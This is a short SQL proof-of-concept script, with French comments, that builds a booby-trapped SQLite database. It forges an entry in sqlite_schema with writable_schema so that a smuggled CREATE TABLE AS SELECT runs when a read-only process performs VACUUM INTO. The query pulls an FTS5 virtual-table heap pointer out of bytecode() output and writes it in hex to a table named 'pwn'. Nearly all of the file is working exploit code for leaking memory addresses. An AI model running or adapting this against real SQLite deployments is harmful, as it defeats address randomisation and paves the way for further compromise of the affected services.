-- Base piegee : fuite d'un pointeur TAS (Fts5Table*) par bytecode() -> p4 "vtab:%p"
-- dans le SELECT smuggle execute par VACUUM main INTO (connexion READONLY, comme backupd).
-- A lancer avec le CLI SQLite 3.54.0 :
--   sqlite3_354 leak_vtab.db < leak_vtab_build.sql
-- Puis :  sim run leak_vtab.db leak_vtab_out.db
-- La table pwn de la base de sortie contient l'adresse en hex (16 car.) du sqlite3_vtab*
-- de la table FTS5 `ft` (= Fts5Table* en heap).
.dbconfig defensive off
CREATE VIEW pwn AS SELECT 1 AS z;
CREATE VIRTUAL TABLE ft USING fts5(a);
INSERT INTO ft VALUES('hello');
PRAGMA writable_schema=ON;
INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','pwn','pwn',2,'CREATE TABLE IF NOT EXISTS pwn AS WITH RECURSIVE p(s) AS (SELECT p4 FROM bytecode(''SELECT * FROM ft'') WHERE p4 LIKE ''vtab:%'' LIMIT 1), h(s) AS (SELECT CASE WHEN upper(substr(s,6,2))=''0X'' THEN upper(substr(s,8)) ELSE upper(substr(s,6)) END FROM p), n1(i,n) AS (SELECT 1,0 UNION ALL SELECT i+1, n*16 + instr(''0123456789ABCDEF'',substr(h.s,i,1))-1 FROM n1,h WHERE i<=length(h.s)) SELECT printf(''%016X'', n) AS v FROM n1 WHERE i>length((SELECT s FROM h))');
